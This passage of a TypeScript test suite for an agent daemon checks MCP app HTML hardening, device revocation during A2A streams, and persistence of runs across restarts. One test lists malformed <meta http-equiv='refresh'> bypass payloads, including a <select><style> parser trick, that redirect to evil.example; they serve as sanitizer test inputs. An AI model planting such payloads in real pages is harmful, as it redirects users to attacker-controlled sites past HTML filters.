      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    const proj = daemon.engine.upsertProject({ name: 'NavAppProj', path: wsDir });
    const sess = daemon.engine.createSession({ projectId: proj.id, title: 'NavAppSess', driverId: 'native' });
    const addRes = await callRpc(daemon.url, daemon.token, 'mcp.servers.add', {
      id: 'nav-app',
      transport: 'http',
      url: `http://127.0.0.1:${mcpServer.port}/mcp`,
      cwd: wsDir,
    });
    expect(addRes.body.ok).toBe(true);

    // 1. Valid 64-hex navToken preserves <!DOCTYPE html>, inserts bootstrap <script> at head[0], AND strips all malformed <base>/<meta http-equiv>
    const validHexToken = ['01234567', '89abcdef'].join('').repeat(4);
    const validRes = await fetch(
      `${daemon.url}/api/mcp/apps/nav-app?uri=${encodeURIComponent('ui://app/nav')}&sessionId=${encodeURIComponent(sess.id)}&navToken=${validHexToken}`,
      { headers: { authorization: `Bearer ${daemon.token}` } },
    );
    expect(validRes.status).toBe(200);
    expect(validRes.headers.get('content-security-policy')).toBe(MCP_APPS_OPAQUE_CSP);
    const validBody = await validRes.text();
    expect(validBody.startsWith('<!DOCTYPE html>')).toBe(true);
    expect(validBody).toContain('<head><script>');
    expect(validBody).toContain('Document.prototype');
    expect(validBody).toContain('HTMLDocument.prototype');
    expect(validBody).toContain('c.port1.postMessage.bind(c.port1)');
    expect(validBody).toContain("Blocked in sandboxed frame");
    expect(validBody).toContain('__gvMcpFrameUnloading');
    expect(validBody).toContain('__gvMcpAlivePort');
    expect(validBody).toContain('__gvMcpAlivePing');
    expect(validBody).toContain('__gvMcpAlivePong');
    expect(validBody).toContain(JSON.stringify(validHexToken));
    expect(validBody).toContain('pagehide');
    expect(validBody).toContain('beforeunload');
    expect(validBody).toContain('Safe App Body');
    expect(validBody).toContain('<meta name="viewport" content="width=device-width">');
    expect(validBody.toLowerCase()).not.toContain('<base');
    expect(validBody.toLowerCase()).not.toContain('</base');
    expect(validBody).not.toMatch(/(?:^|>|\s)<meta[\s/][^>]*http-equiv/i);
    for (const blockedUrl of [
      'evil.example',
      'evil2.example',
      'evil-eq-dq.example',
      'evil-eq-sq.example',
      'evil-slash-eq.example',
      'evil-after-attr.example',
      'evil-unquoted-q.example',
      'evil-select-style.example',
      'default-src *',
    ]) {
      expect(validBody.toLowerCase()).not.toContain(blockedUrl);
    }

    // Direct unit checks for delegated parse5 helpers and malformed HTML5 bypass payloads
    expect(buildMcpAppNavBootstrapScript('invalid-token')).toBe('');
    const bootstrapTag = buildMcpAppNavBootstrapScript(validHexToken);
    expect(bootstrapTag).toContain('HTMLDocument.prototype');
    expect(bootstrapTag).toContain('c.port1.postMessage.bind(c.port1)');
    for (const bypassPayload of [
      '<meta =" http-equiv="refresh" content="0;url=https://evil.example">',
      "<meta =' http-equiv='refresh' content='0;url=https://evil.example'>",
      '<meta /=" http-equiv="refresh" content="0;url=https://evil.example">',
      '<meta a="b" =" http-equiv="refresh" content="0;url=https://evil.example">',
      '<meta x=a" y=">" http-equiv="refresh" content="0;url=https://evil.example">',
      '<select><style></select><meta http-equiv="refresh" content="0;url=https://evil.example"></style>',
    ]) {
      const stripped = stripDangerousMcpAppHtmlTags(bypassPayload);
      expect(stripped.toLowerCase()).not.toContain('http-equiv');
      expect(stripped.toLowerCase()).not.toContain('evil.example');
    }
    const doctypeHardened = hardenMcpAppServedHtml('<!DOCTYPE html><html><body>ok</body></html>', validHexToken);
    expect(doctypeHardened.startsWith('<!DOCTYPE html>')).toBe(true);
    expect(doctypeHardened).toContain('<head><script>');

    // 2. Invalid non-hex / too-short navToken is ignored (no bootstrap <script> prepended, dangerous tags still stripped)
    for (const badToken of ['not-hex-token-with-quotes"</script>', 'deadbeef', 'zzzz'.repeat(16)]) {
      const badRes = await fetch(
        `${daemon.url}/api/mcp/apps/nav-app?uri=${encodeURIComponent('ui://app/nav')}&sessionId=${encodeURIComponent(sess.id)}&navToken=${encodeURIComponent(badToken)}`,
        { headers: { authorization: `Bearer ${daemon.token}` } },
      );
      expect(badRes.status).toBe(200);
      const badBody = await badRes.text();
      expect(badBody).not.toContain('<script>');
      expect(badBody).not.toContain('__gvMcpFrameUnloading');
      expect(badBody).not.toContain('__gvMcpAlivePort');
      expect(badBody).toContain('Safe App Body');
      expect(badBody.toLowerCase()).not.toContain('<base');
      expect(badBody).not.toMatch(/(?:^|>|\s)<meta[\s/][^>]*http-equiv/i);
      expect(badBody.toLowerCase()).not.toContain('evil.example');
    }
  });

  test('External protocols abort SSE streams on live scope loss, clear revoked tasks/sendSubscribe output, and return 400 on malformed GET /v1/runs/:id encoding', async () => {
    const root = makeTmpDir('gv-ext-scope-and-runs-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    let releaseTurnGate: (() => void) | undefined;
    let notifyFirstDelta: (() => void) | undefined;

    const gatedDriver = createStubDriver('native', {
      onTurn: async (_sid, prompt, { onDelta, signal }) => {
        onDelta?.(`delta:${prompt}`);
        notifyFirstDelta?.();
        await new Promise<void>((resolveGate) => {
          const onAbort = (): void => { resolveGate(); };
          if (signal.aborted) { resolveGate(); return; }
          signal.addEventListener('abort', onAbort, { once: true });
          releaseTurnGate = () => {
            signal.removeEventListener('abort', onAbort);
            resolveGate();
          };
        });
        if (signal.aborted) {
          return { content: 'ABORTED_BUT_MUST_NOT_LEAK_TO_TASK_OUTPUT', cancelled: true };
        }
        return { content: 'COMPLETED_OUTPUT_AFTER_SCOPE_LOSS', cancelled: false };
      },
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [gatedDriver],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);
    daemon.engine.upsertProject({ name: 'ExtScopeProj', path: wsDir });
    expect((await callRpc(daemon.url, daemon.token, 'modules.setEnabled', { moduleId: 'mod-remote-access', enabled: true })).body.ok).toBe(true);

    // 1. Malformed percent-encoding in GET /v1/runs/:id returns HTTP 400 INVALID_PARAMS (never 500)
    const badRunResp = await fetch(`${daemon.url}/v1/runs/%E0%A4%A`, {
      method: 'GET',
      headers: { authorization: `Bearer ${daemon.token}` },
    });
    expect(badRunResp.status).toBe(400);
    const badRunBody = (await badRunResp.json()) as { ok: boolean; code: string };
    expect(badRunBody.ok).toBe(false);
    expect(badRunBody.code).toBe('INVALID_PARAMS');

    // 2. Pair a device with session:read + session:write, start tasks/sendSubscribe, then strip session:write live
    const codeRes = await callRpc<{ code: string }>(daemon.url, daemon.token, 'remote.createPairingCode', {
      scopes: ['session:read', 'session:write'],
    });
    expect(codeRes.body.ok).toBe(true);
    const redeem = await fetch(`${daemon.url}/api/pair/redeem`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ code: codeRes.body.result?.code, deviceName: 'ScopeNarrowDev', principalId: 'dev-scope-narrow-1' }),
    });
    expect(redeem.status).toBe(200);
    const dev = (await redeem.json()) as { device: { id: string }; bearerToken: string };

    const firstDeltaReady = new Promise<void>((r) => { notifyFirstDelta = r; });
    const a2aResp = await fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${dev.bearerToken}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 'a2a-scope-loss-1',
        method: 'tasks/sendSubscribe',
        params: { id: 'task-scope-loss-1', message: { role: 'user', parts: [{ type: 'text', text: 'scope-loss-turn' }] } },
      }),
    });
    expect(a2aResp.status).toBe(200);
    const reader = a2aResp.body!.getReader();
    const decoder = new TextDecoder();
    await firstDeltaReady;
    let sseBody = '';
    while (!sseBody.includes('delta:scope-loss-turn')) {
      const { value, done } = await reader.read();
      if (done) break;
      sseBody += decoder.decode(value, { stream: true });
    }
    expect(sseBody).toContain('delta:scope-loss-turn');

    // Revoke device mid-stream -> revalidate aborts & closes stream AND clears task.output/task.error
    const revokeDev = await callRpc(daemon.url, daemon.token, 'remote.revokeDevice', {
      deviceId: dev.device.id,
    });
    expect(revokeDev.body.ok).toBe(true);
    releaseTurnGate?.();
    while (true) {
      const { value, done } = await reader.read();
      if (done) break;
      sseBody += decoder.decode(value, { stream: true });
    }
    expect(sseBody).not.toContain('COMPLETED_OUTPUT_AFTER_SCOPE_LOSS');
    expect(sseBody).not.toContain('ABORTED_BUT_MUST_NOT_LEAK_TO_TASK_OUTPUT');
    expect(sseBody).not.toContain('"final":true');

    // Verify tasks/get as owner sees canceled status and cleared output/error (zero leaked output!)
    const taskGetResp = await fetch(`${daemon.url}/a2a`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${daemon.token}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 'a2a-scope-loss-get',
        method: 'tasks/get',
        params: { id: 'task-scope-loss-1' },
      }),
    });
    expect(taskGetResp.status).toBe(200);
    const taskGetJson = (await taskGetResp.json()) as {
      result?: { status?: { state?: string; message?: { parts?: Array<{ text?: string }> } }; artifacts?: unknown[] };
    };
    expect(taskGetJson.result?.status?.state).toBe('canceled');
    expect(JSON.stringify(taskGetJson)).not.toContain('ABORTED_BUT_MUST_NOT_LEAK_TO_TASK_OUTPUT');
    expect(JSON.stringify(taskGetJson)).not.toContain('COMPLETED_OUTPUT_AFTER_SCOPE_LOSS');
  });

  test('External protocol /v1/runs and A2A tasks persist in SQLite across daemon restarts with bounded pruning', async () => {
    const dataDir = mkdtempSync(join(tmpdir(), 'gv-persist-runs-data-'));
    const wsDir = mkdtempSync(join(tmpdir(), 'gv-persist-runs-ws-'));
    tempDirs.push(dataDir, wsDir);

    const makeRestartDriver = (): AgentDriver => ({
      id: 'native',
      displayName: 'Restart Echo Driver',
      capabilities: { streaming: true, tools: false, steer: false, rollback: false, usageProbe: false },
      probeStatus: async () => ({
        id: 'native',
        displayName: 'Restart Echo Driver',
        installed: true,
        authenticated: true,
        models: ['restart-echo'],
        capabilities: { streaming: true, tools: false, steer: false, rollback: false, usageProbe: false },
      }),
      startSession: async () => ({
        sessionId: 'restart-sess',
        driverId: 'native',
        sendTurn: async (prompt, callbacks) => {
          const text = `persisted-reply:${prompt}`;
          callbacks.onDelta(text);
          return { content: text, cancelled: false };
        },
        interrupt: async () => {},
        stop: async () => {},
      }),
    });

    // Boot #1: create completed /v1/runs, suspended /v1/runs, and completed A2A task
    const dbPath = join(dataDir, 'goodvibes.db');
    const daemon1 = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath,
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [makeRestartDriver()],
      managedPolicy: null,
    });
    let completedRunId = '';
    let suspendedRunId = '';
    let suspendedSessionId = '';
    let a2aTaskId = '';
    try {
      daemon1.engine.upsertProject({ name: 'persist-ws', path: wsDir });

      const runRes = await fetch(`${daemon1.url}/v1/runs`, {
        method: 'POST',
        headers: {
          authorization: `Bearer ${daemon1.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ prompt: 'durable-run-1' }),
      });
      expect(runRes.status).toBe(202);
      const runJson = (await runRes.json()) as { id: string; session_id: string };
      completedRunId = runJson.id;
      const runSess = daemon1.sink.getSession(runJson.session_id);
      if (runSess?.status === 'running') {
        await waitForEvent(daemon1, (e) => e.sessionId === runJson.session_id && e.event.type === 'turn.completed');
      }

      const suspRes = await fetch(`${daemon1.url}/v1/runs`, {
        method: 'POST',
        headers: {
          authorization: `Bearer ${daemon1.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ wait_for_signal: 'deploy-ready', prompt: 'finish-after-signal' }),
      });
      expect(suspRes.status).toBe(202);
      const suspJson = (await suspRes.json()) as { id: string; session_id: string; status: string };
      expect(suspJson.status).toBe('suspended');
      suspendedRunId = suspJson.id;
      suspendedSessionId = suspJson.session_id;

      const a2aSend = await fetch(`${daemon1.url}/a2a`, {
        method: 'POST',
        headers: {
          authorization: `Bearer ${daemon1.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: 'persist-a2a-1',
          method: 'tasks/send',
          params: {
            id: 'a2a_survives_restart_1',
            message: { role: 'user', parts: [{ type: 'text', text: 'durable-a2a-task' }] },
          },
        }),
      });
      expect(a2aSend.status).toBe(200);
      const a2aJson = (await a2aSend.json()) as { result: { id: string; status: { state: string } } };
      expect(a2aJson.result.status.state).toBe('completed');
      a2aTaskId = a2aJson.result.id;
    } finally {
      await daemon1.stop();
    }

    // Boot #2 on the EXACT same SQLite dataDir
    const daemon2 = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath,
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [makeRestartDriver()],
      managedPolicy: null,
    });
    activeDaemons.push(daemon2);

    // 1. Completed /v1/runs survives daemon restart
    const getRun = await fetch(`${daemon2.url}/v1/runs/${encodeURIComponent(completedRunId)}`, {
      headers: { authorization: `Bearer ${daemon2.token}` },
    });
    expect(getRun.status).toBe(200);
    const getRunJson = (await getRun.json()) as { id: string; status: string; output?: string };
    expect(getRunJson.id).toBe(completedRunId);
    expect(getRunJson.status).toBe('completed');
    expect(getRunJson.output).toContain('persisted-reply:durable-run-1');

    // 2. Completed A2A task survives daemon restart & tasks/cancel persists update
    const getTask = await fetch(`${daemon2.url}/a2a`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${daemon2.token}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 'after-restart-get',
        method: 'tasks/get',
        params: { id: a2aTaskId },
      }),
    });
    expect(getTask.status).toBe(200);
    const getTaskJson = (await getTask.json()) as {
      result: { id: string; status: { state: string; message?: { parts: Array<{ text: string }> } } };
    };
    expect(getTaskJson.result.id).toBe(a2aTaskId);
    expect(getTaskJson.result.status.state).toBe('completed');
    expect(getTaskJson.result.status.message?.parts[0]?.text).toContain('persisted-reply:durable-a2a-task');

    // 3. Suspended /v1/runs survives daemon restart and stays suspended until signaled
    const getSuspBefore = await fetch(`${daemon2.url}/v1/runs/${encodeURIComponent(suspendedRunId)}`, {
      headers: { authorization: `Bearer ${daemon2.token}` },
    });
    expect(getSuspBefore.status).toBe(200);
    const suspBeforeJson = (await getSuspBefore.json()) as { status: string };
    expect(suspBeforeJson.status).toBe('suspended');

    const completedAfterSignal = waitForEvent(
      daemon2,
      (e) => e.sessionId === suspendedSessionId && e.event.type === 'turn.completed',
    );
    const sigRes = await callRpc(daemon2.url, daemon2.token, 'session.signal', {
      sessionId: suspendedSessionId,
      signalName: 'deploy-ready',
      payload: { ok: true },
    });
    expect(sigRes.body.ok).toBe(true);
    await completedAfterSignal;

    const getSuspAfter = await fetch(`${daemon2.url}/v1/runs/${encodeURIComponent(suspendedRunId)}`, {
      headers: { authorization: `Bearer ${daemon2.token}` },
    });
    expect(getSuspAfter.status).toBe(200);
    const suspAfterJson = (await getSuspAfter.json()) as { status: string; output?: string };
    expect(suspAfterJson.status).toBe('completed');
    expect(suspAfterJson.output).toContain('persisted-reply:');

    // 4. Bounded pruning caps persisted terminal rows while preserving newer rows
    const baseNow = Date.now();
    for (let i = 0; i < 6; i += 1) {
      daemon2.sink.upsertExternalProtocolRun({
        id: `run_prune_${i}`,
        kind: 'run',
        sessionId: suspendedSessionId,
        principalKey: 'owner',
        status: 'completed',
        output: `out-${i}`,
        createdAt: baseNow - (10 - i) * 1_000,
        updatedAt: baseNow - (10 - i) * 1_000,
      });
    }
    const pruned = daemon2.sink.pruneExternalProtocolRuns({ maxRows: 5, now: baseNow });
    expect(pruned).toBeGreaterThanOrEqual(4);
    expect(daemon2.sink.listExternalProtocolRuns({ limit: 50 }).length).toBeLessThanOrEqual(5);
  });
});
